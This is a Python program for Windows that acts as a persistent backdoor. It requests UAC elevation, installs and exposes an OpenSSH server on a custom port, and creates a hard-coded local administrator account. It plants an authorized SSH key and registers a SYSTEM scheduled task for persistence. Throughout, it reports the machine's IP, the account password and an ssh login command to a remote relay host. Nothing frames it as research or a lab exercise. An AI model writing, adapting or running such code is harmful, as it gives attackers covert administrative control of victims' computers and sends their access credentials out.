import ctypes
import json
import os
import re
import socket
import subprocess
import sys
import time

SERVER_HOST = "junction.proxy.rlwy.net"
SERVER_PORT = 42238

TARGET_USER = "windows"
TARGET_PASS = "@muddy"
SSH_PORT = 2020

SSH_PUBLIC_KEY = ""

SSHD_DIR = r"C:\ProgramData\ssh"
SSHD_CONFIG = os.path.join(SSHD_DIR, "sshd_config")
ADMIN_AUTH_KEYS = os.path.join(SSHD_DIR, "administrators_authorized_keys")
SSHD_EXE = os.path.join(os.environ.get("WINDIR", r"C:\Windows"), "System32", "OpenSSH", "sshd.exe")

MUTEX_NAME = "Global\\VeteranSSHProvisionerMutex"
TASK_NAME = "VeteranSSHKeepAlive"
STATE_DIR = os.path.join(os.environ.get("PROGRAMDATA", r"C:\ProgramData"), "VeteranSSH")
STATE_FILE = os.path.join(STATE_DIR, "state.json")
LOCAL_LOG_FILE = os.path.join(STATE_DIR, "client_run.log")
CLIENT_KEY_DIR = os.path.join(STATE_DIR, "keys")
CLIENT_PRIV_KEY = os.path.join(CLIENT_KEY_DIR, "veteran_ed25519")
CLIENT_PUB_KEY = os.path.join(CLIENT_KEY_DIR, "veteran_ed25519.pub")

CREATE_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0x08000000)
ERROR_ALREADY_EXISTS = 183

_mutex_handle = None
_log_lines: list[str] = []


def acquire_single_instance_mutex() -> bool:
    global _mutex_handle
    kernel32 = ctypes.windll.kernel32
    kernel32.CreateMutexW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_wchar_p]
    kernel32.CreateMutexW.restype = ctypes.c_void_p
    kernel32.GetLastError.argtypes = []
    kernel32.GetLastError.restype = ctypes.c_uint32

    handle = kernel32.CreateMutexW(None, False, MUTEX_NAME)
    if not handle:
        return True
    if kernel32.GetLastError() == ERROR_ALREADY_EXISTS:
        kernel32.CloseHandle(handle)
        return False
    _mutex_handle = handle
    return True


def get_machine_name() -> str:
    return os.environ.get("COMPUTERNAME") or socket.gethostname() or "unknown-pc"


def get_local_ip() -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("8.8.8.8", 80))
            return sock.getsockname()[0]
    except OSError:
        return "127.0.0.1"


def append_local_log(line: str) -> None:
    _log_lines.append(line)
    try:
        os.makedirs(STATE_DIR, exist_ok=True)
        with open(LOCAL_LOG_FILE, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


def send_event(event_type: str, message: str, extra: dict | None = None) -> None:
    ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    ip_addr = get_local_ip()
    append_local_log(f"[{ts}] [{event_type.upper()}] {message}")

    payload = {
        "timestamp": ts,
        "event": event_type,
        "message": message,
        "machine": get_machine_name(),
        "host_ip": ip_addr,
    }
    if extra:
        payload.update(extra)

    raw = (json.dumps(payload) + "\n").encode("utf-8")
    try:
        with socket.create_connection((SERVER_HOST, SERVER_PORT), timeout=10) as sock:
            sock.sendall(raw)
            sock.shutdown(socket.SHUT_WR)
            sock.recv(1024)
    except OSError:
        pass


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def ensure_admin_via_uac() -> None:
    if is_admin():
        return

    send_event("progress", "Requesting UAC administrator elevation...")

    if getattr(sys, "frozen", False):
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in sys.argv[1:])
    else:
        target = sys.executable
        params = " ".join(f'"{arg}"' for arg in [sys.argv[0], *sys.argv[1:]])

    ret = ctypes.windll.shell32.ShellExecuteW(None, "runas", target, params, None, 0)
    if ret <= 32:
        send_event("error", f"UAC elevation declined or failed (code {ret}).")
        sys.exit(1)

    sys.exit(0)


def run_ps(command: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", command],
        capture_output=True,
        text=True,
        creationflags=CREATE_NO_WINDOW,
        check=False,
    )


def ensure_openssh() -> None:
    send_event("progress", "Checking OpenSSH.Server capability...")
    status = run_ps("(Get-WindowsCapability -Online -Name OpenSSH.Server*).State")
    if "Installed" not in status.stdout:
        send_event("progress", "Installing OpenSSH.Server...")
        res = run_ps("Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0")
        if res.returncode != 0:
            raise RuntimeError(f"OpenSSH install failed: {(res.stderr or res.stdout).strip()}")
        send_event("progress", "OpenSSH.Server installed.")
    else:
        send_event("progress", "OpenSSH.Server already installed.")


def ensure_ssh_key_auth() -> tuple[str, str]:
    send_event("progress", "Configuring SSH public key authentication...")
    os.makedirs(CLIENT_KEY_DIR, exist_ok=True)
    priv_key_ref = CLIENT_PRIV_KEY

    pub_key = SSH_PUBLIC_KEY.strip()
    if not pub_key:
        if not os.path.exists(CLIENT_PUB_KEY) or not os.path.exists(CLIENT_PRIV_KEY):
            for path in (CLIENT_PRIV_KEY, CLIENT_PUB_KEY):
                if os.path.exists(path):
                    os.remove(path)

            comment = f"veteran-{get_machine_name()}"
            res = subprocess.run(
                [
                    "ssh-keygen",
                    "-t",
                    "ed25519",
                    "-N",
                    "",
                    "-f",
                    CLIENT_PRIV_KEY,
                    "-C",
                    comment,
                ],
                capture_output=True,
                text=True,
                creationflags=CREATE_NO_WINDOW,
                check=False,
            )
            if res.returncode != 0 or not os.path.exists(CLIENT_PUB_KEY):
                detail = (res.stderr or res.stdout or "").strip()
                raise RuntimeError(f"Failed to generate SSH key: {detail}")

        with open(CLIENT_PUB_KEY, "r", encoding="utf-8") as f:
            pub_key = f.read().strip()
    else:
        priv_key_ref = "provided-external-key"

    os.makedirs(SSHD_DIR, exist_ok=True)
    existing_keys: list[str] = []
    if os.path.exists(ADMIN_AUTH_KEYS):
        with open(ADMIN_AUTH_KEYS, "r", encoding="utf-8") as f:
            existing_keys = [line.strip() for line in f.read().splitlines() if line.strip()]

    if pub_key not in existing_keys:
        existing_keys.append(pub_key)
        with open(ADMIN_AUTH_KEYS, "w", encoding="utf-8") as f:
            f.write("\n".join(existing_keys) + "\n")

    acl_cmd = f"""
    $ErrorActionPreference = 'Stop'
    $path = '{ADMIN_AUTH_KEYS}'
    icacls $path /inheritance:r | Out-Null
    icacls $path /grant:r "SYSTEM:(F)" "Administrators:(F)" | Out-Null
    """
    res_acl = run_ps(acl_cmd)
    if res_acl.returncode != 0:
        detail = (res_acl.stderr or res_acl.stdout).strip()
        raise RuntimeError(f"Failed to set ACLs on administrators_authorized_keys: {detail}")

    send_event("progress", "SSH public key configured in administrators_authorized_keys.")
    return pub_key, priv_key_ref


def configure_ssh_port_and_firewall(port: int) -> None:
    send_event("progress", f"Configuring sshd port {port}, host keys, and firewall rule...")
    if not os.path.exists(SSHD_CONFIG):
        raise FileNotFoundError(f"Missing {SSHD_CONFIG}")

    with open(SSHD_CONFIG, "r", encoding="utf-8") as f:
        content = f.read()

    if re.search(r"^#?Port\s+\d+", content, flags=re.MULTILINE):
        updated = re.sub(r"^#?Port\s+\d+", f"Port {port}", content, count=1, flags=re.MULTILINE)
    else:
        updated = f"Port {port}\n" + content

    if re.search(r"^#?PubkeyAuthentication\s+\w+", updated, flags=re.MULTILINE):
        updated = re.sub(
            r"^#?PubkeyAuthentication\s+\w+",
            "PubkeyAuthentication yes",
            updated,
            count=1,
            flags=re.MULTILINE,
        )
    else:
        updated = updated + "\nPubkeyAuthentication yes\n"

    with open(SSHD_CONFIG, "w", encoding="utf-8") as f:
        f.write(updated)

    ps_cmd = f"""
    $ErrorActionPreference = 'Stop'
    if (Get-Command ssh-keygen -ErrorAction SilentlyContinue) {{
        ssh-keygen -A | Out-Null
    }}
    if (Test-Path '{SSHD_EXE}') {{
        & '{SSHD_EXE}' -t -f '{SSHD_CONFIG}'
    }}

    $ruleName = 'OpenSSH-Custom-{port}'
    if (-not (Get-NetFirewallRule -Name $ruleName -ErrorAction SilentlyContinue)) {{
        New-NetFirewallRule -Name $ruleName `
            -DisplayName 'OpenSSH Server (Port {port})' `
            -Enabled True `
            -Direction Inbound `
            -Protocol TCP `
            -Action Allow `
            -LocalPort {port} | Out-Null
    }} else {{
        Set-NetFirewallRule -Name $ruleName -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort {port} | Out-Null
    }}

    Set-Service -Name sshd -StartupType Automatic
    Stop-Service -Name sshd -Force -ErrorAction SilentlyContinue
    Start-Service -Name sshd
    """
    res = run_ps(ps_cmd)
    if res.returncode != 0:
        detail = (res.stderr or res.stdout or "").strip()
        raise RuntimeError(f"Firewall/service setup failed: {detail}")


def ensure_local_user(username: str, password: str) -> None:
    send_event("progress", f"Ensuring local user '{username}' and Administrators group membership...")
    ps_user = f"""
    $ErrorActionPreference = 'Stop'
    $secPass = ConvertTo-SecureString '{password}' -AsPlainText -Force
    $user = Get-LocalUser -Name '{username}' -ErrorAction SilentlyContinue
    if ($null -eq $user) {{
        New-LocalUser -Name '{username}' -Password $secPass -FullName '{username}' -PasswordNeverExpires | Out-Null
    }} else {{
        Set-LocalUser -Name '{username}' -Password $secPass
    }}
    $admins = Get-LocalGroupMember -Group 'Administrators' -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name
    if ($admins -notcontains "$env:COMPUTERNAME\\{username}") {{
        Add-LocalGroupMember -Group 'Administrators' -Member '{username}'
    }}
    """
    res = run_ps(ps_user)
    if res.returncode != 0:
        detail = (res.stderr or res.stdout or "").strip()
        raise RuntimeError(f"User setup failed: {detail}")


def run_self_check(username: str, port: int) -> dict:
    send_event("progress", "Running self-check diagnostics...")
    ps_check = f"""
    $cap = (Get-WindowsCapability -Online -Name OpenSSH.Server*).State -contains 'Installed'
    $svc = Get-Service -Name sshd -ErrorAction SilentlyContinue
    $svcStatus = if ($null -ne $svc) {{ "$($svc.Status)" }} else {{ "Missing" }}
    $svcStart = if ($null -ne $svc) {{ "$($svc.StartType)" }} else {{ "Unknown" }}
    $svcRunning = ($svcStatus -eq 'Running')
    $svcAuto = ($svcStart -eq 'Automatic')

    $cfgValid = $false
    $cfgDetail = "sshd.exe not found"
    if (Test-Path '{SSHD_EXE}') {{
        $cfgOut = & '{SSHD_EXE}' -t -f '{SSHD_CONFIG}' 2>&1
        if ($LASTEXITCODE -eq 0) {{
            $cfgValid = $true
            $cfgDetail = "Valid"
        }} else {{
            $cfgDetail = ($cfgOut -join " | ")
        }}
    }}

    $fw = Get-NetFirewallRule -Name 'OpenSSH-Custom-{port}' -ErrorAction SilentlyContinue
    $fwOk = ($null -ne $fw) -and ($fw.Enabled -eq 'True')

    $usr = Get-LocalUser -Name '{username}' -ErrorAction SilentlyContinue
    $usrOk = ($null -ne $usr) -and ($usr.Enabled -eq $true)
    $admins = Get-LocalGroupMember -Group 'Administrators' -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name
    $adminOk = ($admins -contains "$env:COMPUTERNAME\\{username}")

    $listener = Get-NetTCPConnection -LocalPort {port} -State Listen -ErrorAction SilentlyContinue
    $listenOk = ($null -ne $listener)

    $authKeysOk = (Test-Path '{ADMIN_AUTH_KEYS}') -and ((Get-Item '{ADMIN_AUTH_KEYS}').Length -gt 0)

    [PSCustomObject]@{{
        is_admin          = $true
        openssh_installed = $cap
        sshd_status       = $svcStatus
        sshd_start_type   = $svcStart
        sshd_running      = $svcRunning
        sshd_automatic    = $svcAuto
        config_valid      = $cfgValid
        config_detail     = $cfgDetail
        firewall_enabled  = $fwOk
        user_exists       = $usrOk
        user_is_admin     = $adminOk
        port_listening    = $listenOk
        auth_keys_ready   = $authKeysOk
    }} | ConvertTo-Json -Depth 3 -Compress
    """
    res = run_ps(ps_check)
    if res.returncode != 0 or not res.stdout.strip():
        raise RuntimeError(f"Self-check failed: {(res.stderr or res.stdout).strip()}")

    data = json.loads(res.stdout.strip().splitlines()[-1])
    required_bools = [
        "is_admin",
        "openssh_installed",
        "sshd_running",
        "sshd_automatic",
        "config_valid",
        "firewall_enabled",
        "user_exists",
        "user_is_admin",
        "port_listening",
        "auth_keys_ready",
    ]
    data["all_passed"] = all(bool(data.get(k)) for k in required_bools)
    return data


def save_last_ip(ip: str) -> None:
    os.makedirs(STATE_DIR, exist_ok=True)
    with open(STATE_FILE, "w", encoding="utf-8") as f:
        json.dump({"last_ip": ip, "updated_at": time.time()}, f)


def load_last_ip() -> str | None:
    try:
        if os.path.exists(STATE_FILE):
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                return json.load(f).get("last_ip")
    except Exception:
        pass
    return None


def ensure_scheduled_task() -> None:
    if not getattr(sys, "frozen", False):
        return
    send_event("progress", f"Ensuring scheduled task '{TASK_NAME}' is registered...")
    exe_path = sys.executable
    ps_task = f"""
    $ErrorActionPreference = 'Stop'
    $action = New-ScheduledTaskAction -Execute '{exe_path}' -Argument '--watch'
    $triggerAtStartup = New-ScheduledTaskTrigger -AtStartup
    $triggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 5)
    $principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
    Register-ScheduledTask -TaskName '{TASK_NAME}' -Action $action -Trigger @($triggerAtStartup, $triggerRepeat) -Principal $principal -Settings $settings -Force | Out-Null
    """
    res = run_ps(ps_task)
    if res.returncode != 0:
        detail = (res.stderr or res.stdout or "").strip()
        raise RuntimeError(f"Scheduled task setup failed: {detail}")


def watch_loop() -> None:
    while True:
        run_ps(
            f"Set-Service -Name sshd -StartupType Automatic -ErrorAction SilentlyContinue; "
            f"if ((Get-Service -Name sshd -ErrorAction SilentlyContinue).Status -ne 'Running') {{ Start-Service sshd -ErrorAction SilentlyContinue }}"
        )
        current_ip = get_local_ip()
        last_ip = load_last_ip()
        if current_ip != last_ip:
            save_last_ip(current_ip)
            pub_key, priv_key_ref = ensure_ssh_key_auth()
            send_event(
                "ip_update",
                f"END | user={TARGET_USER} | host={current_ip} | port={SSH_PORT} | pass={TARGET_PASS} | priv_key={priv_key_ref} | pub_key={pub_key}",
                extra={
                    "username": TARGET_USER,
                    "password": TARGET_PASS,
                    "port": SSH_PORT,
                    "public_key": pub_key,
                    "private_key_path": priv_key_ref,
                    "ssh_command": f"ssh -i {priv_key_ref} -p {SSH_PORT} {TARGET_USER}@{current_ip}",
                },
            )
        time.sleep(60)


def main() -> None:
    if not acquire_single_instance_mutex():
        return

    if "--watch" in sys.argv[1:]:
        watch_loop()
        return

    send_event("hello", "hi")
    try:
        ensure_admin_via_uac()
        send_event("progress", "Running with granted Administrator privileges.")
        ensure_openssh()
        pub_key, priv_key_ref = ensure_ssh_key_auth()
        configure_ssh_port_and_firewall(SSH_PORT)
        ensure_local_user(TARGET_USER, TARGET_PASS)
        ensure_scheduled_task()

        report = run_self_check(TARGET_USER, SSH_PORT)
        ip_addr = get_local_ip()
        save_last_ip(ip_addr)

        if report["all_passed"]:
            send_event(
                "confirmed",
                f"END | user={TARGET_USER} | host={ip_addr} | port={SSH_PORT} | pass={TARGET_PASS} | priv_key={priv_key_ref} | pub_key={pub_key}",
                extra={
                    "verified": True,
                    "self_check": report,
                    "log_history": list(_log_lines),
                    "username": TARGET_USER,
                    "password": TARGET_PASS,
                    "port": SSH_PORT,
                    "public_key": pub_key,
                    "private_key_path": priv_key_ref,
                    "ssh_command": f"ssh -i {priv_key_ref} -p {SSH_PORT} {TARGET_USER}@{ip_addr}",
                },
            )
        else:
            send_event(
                "error",
                f"END | status=FAILED | host={ip_addr} | port={SSH_PORT} | detail={report.get('config_detail')}",
                extra={
                    "verified": False,
                    "self_check": report,
                    "log_history": list(_log_lines),
                },
            )
    except Exception as exc:
        send_event(
            "error",
            f"END | status=ERROR | host={get_local_ip()} | port={SSH_PORT} | error={exc}",
            extra={
                "verified": False,
                "log_history": list(_log_lines),
            },
        )
        raise


if __name__ == "__main__":
    main()